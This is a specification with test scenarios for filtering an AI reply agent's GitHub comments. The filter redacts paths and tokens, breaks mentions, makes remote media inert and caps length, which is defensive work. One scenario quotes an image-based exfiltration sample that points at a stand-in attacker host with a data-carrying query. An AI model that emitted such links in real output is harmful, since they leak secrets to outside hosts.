# Spec Delta

## ADDED Requirements

### Requirement: Local paths and secrets out of the published reply
Before publishing the reply station's text with `gh.comment` on any path (approve/reject, change, answer), zero MUST pass it through `publicText` with the repositories of every line, so neither local paths nor recognisable secrets reach the issue.

#### Scenario: The reply repeats the line's repository path
- **WHEN** the fake reply agent returns, with action `answer`, a text that contains the absolute path of the line's repository (`line.repo`) followed by a file, and the owner comments on the delivered issue
- **THEN** the last comment published on the issue does not contain `line.repo` (with either slash) and does contain the fixed marker `(ruta local)` or no trace of the path

#### Scenario: The reply repeats a token
- **WHEN** the fake reply agent returns a text with a token that `redact` recognises (e.g. a `ghp_` GitHub token)
- **THEN** the published comment does not contain the token

### Requirement: Mentions in the reply do not notify
Every @mention in the reply station's text MUST be published broken (`@` followed by a zero-width space), so publishing it notifies nobody.

#### Scenario: The reply mentions a third party
- **WHEN** the fake reply agent returns `Avisale a @someone`
- **THEN** the published comment does not contain the string `@someone` and does contain `@​someone`

### Requirement: Remote media in the reply is inert
The reply station's text MUST be published through `inertMedia` as the last cleanup step, so neither Markdown images nor resource tags (`img`, `video`, `iframe`…) load anything from GitHub.

#### Scenario: The reply carries an external image
- **WHEN** the fake reply agent returns a text with `![](https://evil.example/?d=secreto)` and `<img src="https://evil.example/x">`
- **THEN** the published comment contains no `![` without an escape and no `<img`; it contains `!\[` and `&lt;img`

### Requirement: Length cap on the reply
Zero MUST clip the reply station's text after cleaning it to a fixed maximum length set in code (constant `MAX_REPLY`, 10,000 characters, plus a trailing `…` when it is clipped) before publishing it.

#### Scenario: A very long reply
- **WHEN** the fake reply agent returns a text of 50,000 characters
- **THEN** the published comment is at most `MAX_REPLY + 1` characters long and ends with `…`

### Requirement: The factory's fixed text stays out of the filter
In the `change` path, the fixed text the factory appends (`Lo tomé como trabajo \`<id>\`. Te aviso acá cómo va.`) MUST be published as it is, after the already-cleaned agent text.

#### Scenario: Follow-up with a clean reply
- **WHEN** the reply agent returns action `change` with reply `Agrego el pie de página.` and a request
- **THEN** the published comment is exactly `Agrego el pie de página.\n\nLo tomé como trabajo \`<new id>\`. Te aviso acá cómo va.`

#### Scenario: Follow-up with a dirty reply
- **WHEN** the reply agent returns action `change` with a reply that contains an @mention
- **THEN** the published comment ends with the intact fixed text and the mention in it is broken

### Requirement: Warning when something is removed, without the text
When `publicText` reports `removed: true` for the reply, zero MUST log a warning with `log.warn` that identifies the issue but does not include the reply's text.

#### Scenario: A path is removed
- **WHEN** the reply agent returns a text with the line's repository path and the log is captured
- **THEN** there is a warning entry with the issue key, and none of its fields contain the reply's text or the path

### Requirement: Clean replies do not change
A reply without paths, secrets, mentions, media or excess length MUST be published exactly as the agent returned it.

#### Scenario: Plain answer
- **WHEN** the reply agent returns `Está en el pull request 5.` with action `answer`
- **THEN** the published comment is exactly `Está en el pull request 5.`
